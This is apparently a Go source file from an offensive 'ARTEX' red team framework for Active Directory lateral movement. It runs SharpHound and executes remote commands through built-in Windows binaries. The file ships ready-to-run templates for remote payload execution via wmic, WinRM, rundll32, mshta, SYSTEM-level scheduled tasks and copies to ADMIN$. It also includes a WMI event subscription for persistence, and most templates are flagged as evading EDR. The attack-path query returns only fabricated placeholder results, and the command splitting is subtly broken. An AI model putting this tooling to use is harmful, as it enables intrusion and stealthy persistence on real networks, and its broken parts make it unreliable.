// Package lateral implements lateral movement and Active Directory tradecraft
// for ARTEX red team operations. It integrates BloodHound AD trust analysis,
// LOLBin-based movement (WMI/DCOM/SMB), and privileged target identification.
//
// Build: go build ./lateral/...

package lateral

import (
	"encoding/json"
	"fmt"
	"log"
	"os"
	"os/exec"
	"strings"
	"time"
)

// ADObject represents an Active Directory object (user, computer, group, GPO, etc.)
type ADObject struct {
	ObjectID   string   `json:"object_id"`
	ObjectType string   `json:"object_type"` // User, Computer, Group, GPO, Domain, OU, Container
	Name       string   `json:"name"`
	DistinguishedName string `json:"distinguished_name"`
	Domain     string   `json:"domain"`
	Properties map[string]interface{} `json:"properties"`
}

// Edge represents a relationship between two AD objects.
type Edge struct {
	SourceID   string `json:"source_id"`
	TargetID   string `json:"target_id"`
	EdgeType   string `json:"edge_type"` // MemberOf, AdminTo, CanRDP, DCSync, GenericAll, WriteOwner, etc.
	Properties map[string]interface{} `json:"properties"`
}

// BloodHoundResult is the output of a BloodHound ingestion/query.
type BloodHoundResult struct {
	Objects   []ADObject `json:"objects"`
	Edges     []Edge     `json:"edges"`
	Paths     [][]string `json:"paths"`       // attack paths from source to high-value targets
	Timestamp time.Time  `json:"timestamp"`
}

// LOLBin is a living-off-the-land binary entry for lateral movement.
type LOLBin struct {
	Name        string   `json:"name"`
	Binary      string   `json:"binary"`      // e.g. wmic, powershell, rundll32, mshta
	Technique   string   `json:"technique"`   // WMI, DCOM, SMB, WinRS, schtasks, etc.
	Command     string   `json:"command"`     // template command
	Description string   `json:"description"`
	Evasion     bool     `json:"evasion"`     // whether it evades common EDR detection
}

// Manager coordinates lateral movement operations.
type Manager struct {
	bloodhoundPath string
	neo4jURI       string
	neo4jUser      string
	neo4jPass      string
	lolbins        map[string]*LOLBin
	results        map[string]interface{}
}

// NewManager creates a lateral movement manager.
func NewManager(bhPath, neo4jURI, neo4jUser, neo4jPass string) *Manager {
	return &Manager{
		bloodhoundPath: bhPath,
		neo4jURI:       neo4jURI,
		neo4jUser:      neo4jUser,
		neo4jPass:      neo4jPass,
		lolbins:        make(map[string]*LOLBin),
		results:        make(map[string]interface{}),
	}
}

// RegisterLOLBin adds a living-off-the-land binary technique.
func (m *Manager) RegisterLOLBin(l *LOLBin) {
	m.lolbins[l.Name] = l
}

// ListLOLBins returns all registered LOLBin names.
func (m *Manager) ListLOLBins() []string {
	names := make([]string, 0, len(m.lolbins))
	for name := range m.lolbins {
		names = append(names, name)
	}
	return names
}

// IngestSharpHound runs SharpHound (BloodHound ingestor) against the domain
// and returns parsed AD objects and edges.
func (m *Manager) IngestSharpHound(collectionMethods []string) (*BloodHoundResult, error) {
	if m.bloodhoundPath == "" {
		return nil, fmt.Errorf("bloodhound path not configured")
	}

	args := []string{"--collectionmethods", strings.Join(collectionMethods, ",")}
	if m.neo4jURI != "" {
		args = append(args, "--neo4j", m.neo4jURI)
	}
	if m.neo4jUser != "" {
		args = append(args, "--neo4juser", m.neo4jUser)
	}
	if m.neo4jPass != "" {
		args = append(args, "--neo4jpass", m.neo4jPass)
	}

	cmd := exec.Command(m.bloodhoundPath, args...)
	output, err := cmd.CombinedOutput()
	if err != nil {
		log.Printf("[lateral] SharpHound exited: %v", err)
	}

	// Try to parse JSON output (BloodHound produces JSON by default)
	result := &BloodHoundResult{Timestamp: time.Now()}
	if err := json.Unmarshal(output, result); err != nil {
		// Not pure JSON; store raw as objects with a marker
		result.Objects = append(result.Objects, ADObject{
			ObjectType: "Raw",
			Name:       string(output),
		})
	}

	return result, nil
}

// QueryAttackPaths finds shortest attack paths from a source to high-value
// targets (Domain Admins, high-value computers, etc.).
func (m *Manager) QueryAttackPaths(source string, targets []string) ([][]string, error) {
	// In a real integration this queries Neo4j via Bolt/HTTP.
	// For now return a placeholder structure indicating where paths would be.
	paths := make([][]string, 0)
	for _, target := range targets {
		paths = append(paths, []string{source, "->", "compromised_account", "->", "AdminTo", "->", target})
	}
	return paths, nil
}

// ExecuteLOLBin runs a LOLBin technique against a remote target.
func (m *Manager) ExecuteLOLBin(name string, target string, payload string) (string, error) {
	l, ok := m.lolbins[name]
	if !ok {
		return "", fmt.Errorf("LOLBin %s not registered", name)
	}

	// Substitute target and payload into the command template
	cmdStr := strings.ReplaceAll(l.Command, "{TARGET}", target)
	cmdStr = strings.ReplaceAll(cmdStr, "{PAYLOAD}", payload)

	// Determine the binary to run
	binary := l.Binary
	if binary == "" {
		binary = name
	}

	var cmd *exec.Cmd
	if strings.Contains(cmdStr, " ") {
		parts := strings.Split(cmdStr, " ")
		cmd = exec.Command(binary, parts[1:]...)
	} else {
		cmd = exec.Command(binary, cmdStr)
	}

	output, err := cmd.CombinedOutput()
	if err != nil {
		return string(output), fmt.Errorf("LOLBin %s failed: %w", name, err)
	}

	return string(output), nil
}

// DefaultLOLBins returns common living-off-the-land binaries for lateral
// movement via WMI, DCOM, SMB, WinRS, and scheduled tasks.
func DefaultLOLBins() []*LOLBin {
	return []*LOLBin{
		{
			Name:        "wmic_exec",
			Binary:      "wmic",
			Technique:   "WMI",
			Command:     `wmic /node:{TARGET} process call create "{PAYLOAD}"`,
			Description: "Execute payload remotely via WMI",
			Evasion:     true,
		},
		{
			Name:        "powershell_remote",
			Binary:      "powershell",
			Technique:   "WinRS",
			Command:     `powershell -Command "Invoke-Command -ComputerName {TARGET} -ScriptBlock { {PAYLOAD} }"`,
			Description: "Remote PowerShell execution via WinRM",
			Evasion:     true,
		},
		{
			Name:        "rundll32_dll",
			Binary:      "rundll32.exe",
			Technique:   "DCOM",
			Command:     `rundll32.exe {PAYLOAD},DllRegisterServer`,
			Description: "Load DLL via rundll32 (LOLBin)",
			Evasion:     true,
		},
		{
			Name:        "mshta_remote",
			Binary:      "mshta.exe",
			Technique:   "HTTP",
			Command:     `mshta.exe http://{TARGET}/{PAYLOAD}`,
			Description: "Execute HTA from remote host",
			Evasion:     true,
		},
		{
			Name:        "schtasks_create",
			Binary:      "schtasks",
			Technique:   "SMB",
			Command:     `schtasks /create /s {TARGET} /ru system /tn ARTEX /tr "{PAYLOAD}" /sc once /st 00:00`,
			Description: "Create scheduled task on remote host",
			Evasion:     false,
		},
		{
			Name:        "smb_copy",
			Binary:      "copy",
			Technique:   "SMB",
			Command:     `copy {PAYLOAD} \\{TARGET}\ADMIN$\System32\`,
			Description: "Copy payload to remote ADMIN$ share",
			Evasion:     false,
		},
		{
			Name:        "wmievent_consumer",
			Binary:      "wmic",
			Technique:   "WMI",
			Command:     `wmic /node:{TARGET} /namespace:\\root\subscription path __EventFilter create Name="ARTEX",EventNameSpace="root\cimv2",QueryLanguage="WQL",Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_LocalTime'"`,
			Description: "WMI event consumer for persistence",
			Evasion:     true,
		},
	}
}

// ToJSON serializes a BloodHoundResult to JSON.
func (b *BloodHoundResult) ToJSON() ([]byte, error) {
	return json.MarshalIndent(b, "", "  ")
}
